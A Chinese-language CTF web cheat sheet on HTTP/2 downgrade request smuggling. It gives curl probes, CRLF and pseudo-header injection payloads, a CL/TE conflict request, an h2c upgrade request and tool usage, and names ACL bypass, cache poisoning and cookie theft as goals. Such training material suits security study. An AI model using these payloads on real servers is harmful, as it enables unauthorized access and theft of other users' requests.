---
title: CTF Web - HTTP/2 降级与请求走私
categories:
  - web
topics:
  - HTTP/2
  - 请求走私
  - h2c
  - CRLF 注入
  - 连接合并
  - HPACK
signals:
  - HTTP/2
  - 反向代理
  - Transfer-Encoding
  - 走私
  - h2c
load_when: 题目是 HTTP/2 前端 + HTTP/1.1 后端，或需要绕过代理访问内部接口/走私请求。
---

# CTF Web - HTTP/2 降级与请求走私

> **适用版本**: Nginx/Envoy/HAProxy/CDN 前端、HTTP/1.1 后端、h2c 升级
> **最后更新**: 2026-11-29
> **覆盖**: H2→H1 降级走私、CRLF/伪头注入、CL/TE 冲突、h2c 升级、连接合并、HPACK 与检测
> **参考**: PortSwigger 请求走私、HTB Business CTF 2022 Phishtale、TryHackMe HTTP/2 房间

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 响应 `HTTP/2 200`，但后端行为像 HTTP/1.1（有 `Connection` 头）。
- 前端 CDN/反代，后端 Nginx/Gunicorn。
- 题目提示 “desync”“smuggle”“internal”。
- 可注入 header 值/路径。

### 5 分钟检查清单

```bash
curl -sk --http2 -D- https://target/ -o /dev/null
curl -sk --http2-prior-knowledge -D- https://target/ -o /dev/null
# 试 h2c
curl -s --http2-prior-knowledge http://target/ -D-
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| `server: nginx` + h2 | Nginx 前端，可能降级 |
| `connection: keep-alive` 出现在 h2 响应 | 后端是 H1 |
| `400 Bad Request` 对 `\r\n` | 前端过滤了 CRLF |
| h2c 升级成功 | 可绕过部分代理规则 |

## 核心知识点

### 1. H2 → H1 降级

前端用 HTTP/2 与客户端通信，后端用 HTTP/1.1，代理需要把 H2 头映射成 H1 文本。若映射不严谨：

- 头值中的 `\r\n` 被原样写入后端请求 → 请求拆分。
- `:path` 中的 `?`/`#`/空格处理差异。
- 伪头 `:method`/`:authority` 与 `Host` 冲突。
- `Transfer-Encoding` 与 `Content-Length` 同时存在。

### 2. CRLF 注入

```http
:path: / HTTP/1.1\r\nHost: internal\r\n\r\nGET /admin HTTP/1.1\r\nHost: x
```

或 header 值：

```http
x-foo: bar\r\nTransfer-Encoding: chunked
```

代理若只做字符串拼接，会把后半段当新请求。检测：注入 `\r\n` 后看是否 400/行为变化。

### 3. CL/TE 冲突

```http
POST / HTTP/1.1
Host: target
Content-Length: 4
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
```

前端按 CL、后端按 TE（或反之），剩余字节成为下一个请求。H2 中不能直接发 `Transfer-Encoding`，但可通过降级注入。

### 4. h2c 升级走私

后端支持 h2c（HTTP/2 cleartext）时：

```http
GET / HTTP/1.1
Host: target
Connection: Upgrade, HTTP2-Settings
Upgrade: h2c
HTTP2-Settings: AAMAAABkAAQAAP__
```

代理可能放行升级，后续 H2 帧绕过 H1 规则。工具 `h2csmuggler`。

### 5. 连接合并（Connection Coalescing）

同一 CDN 上多域名解析到同一 IP，H2 可复用连接。若证书覆盖多域，可能跨租户访问。

### 6. HPACK 与头大小

- 动态表压缩，重复头可被索引。
- 过大头触发 `431`/重置。
- 某些代理对 `:authority` 与 `Host` 校验不一致。

### 7. 常见后端差异

| 组件 | 特点 |
| --- | --- |
| Nginx | 严格解析，常拒绝裸 `\r\n` |
| Envoy | 默认规范化，但配置可放开 |
| HAProxy | 对 CL/TE 处理有版本差异 |
| Gunicorn | 宽容，易走私 |
| Node http | 对重复 CL 处理不同 |

## 攻击链与解题流程

### Step 1：确认协议链

```bash
curl -sk --http2 -v https://target/ 2>&1 | grep -E "HTTP/2|server|via"
```

### Step 2：找注入点

- 可反射的 header（`X-Forwarded-*`、`User-Agent`）。
- 路径/查询参数进入后端。
- 上传文件名进入响应头。

### Step 3：探测 CRLF

```bash
curl -sk --http2 https://target/ -H $'X-Test: a\r\nX-Injected: 1' -D-
```

看是否出现 `X-Injected`。

### Step 4：构造走私

- 先确认前端是否按 CL、后端是否按 TE。
- 用时间延迟/下一个请求响应判断。
- 目标是访问 `/admin` 或内部服务。

### Step 5：利用

- 绕过前端 ACL（前端只查第一个请求）。
- 缓存投毒（把响应写给下一个用户）。
- 窃取其他用户请求（含 Cookie）。

## 常见变体与绕过

- **`\r\n` 被过滤**：用 `\n`、Unicode、超长 header 触发截断。
- **H2 伪头顺序**：`:method` 在 `:path` 后可能被拒。
- **`TE: trailers`**：允许 trailer，可能绕过。
- **绝对 URI**：`GET http://internal/ HTTP/1.1`。
- **`Connection: close`**：影响复用。
- **HTTP/3**：QUIC 降级差异（较少见）。

## 工具与脚本模板

### h2csmuggler

```bash
python3 h2csmuggler.py -u https://target/ -x http://127.0.0.1:8080
```

### 原始 H2 发送（Python hyper-h2）

```python
from h2.connection import H2Connection
from h2.config import H2Configuration
import socket

sock = socket.create_connection(("target", 443))
# TLS 略
conn = H2Connection(config=H2Configuration(client_side=True))
conn.initiate_connection()
sock.sendall(conn.data_to_send())
```

### Burp

```text
Repeater → Inspector → 切 HTTP/2 → 改 :path/headers
```

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| 用 curl 默认 H1 | 看不到 H2 行为 | 加 `--http2` |
| 注入 `\r\n` 被 400 | 前端严格 | 试编码/其他头 |
| 误判 CL/TE | 走私不生效 | 用时间盲测 |
| 连接复用干扰 | 结果随机 | 每次新连接 |
| 忽略 CDN | 以为直连后端 | 看 `via`/`server` |
| 目标非幂等 | 重复请求改状态 | 小心 |

## 进阶方向

- HTTP/3 与 QUIC 走私。
- 缓存投毒 + 走私组合。
- 代理协议（PROXY protocol）注入。
- gRPC-Web 降级。

## 参考来源

- [PortSwigger - Request smuggling](https://portswigger.net/web-security/request-smuggling) — 访问于 2026-11-29
- [HTB Business CTF 2022 - Phishtale（H2 走私 + SSTI）](https://www.hackthebox.com/blog/business-ctf-2022-phishtale-writeup) — 访问于 2026-11-29
- [TryHackMe - HTTP/2 Request Smuggling](https://tryhackme.com/room/http2requestsmuggling) — 访问于 2026-11-29
- [h2csmuggler](https://github.com/BishopFox/h2csmuggler) — 访问于 2026-11-29
- [RFC 7540 - HTTP/2](https://datatracker.ietf.org/doc/html/rfc7540) — 访问于 2026-11-29
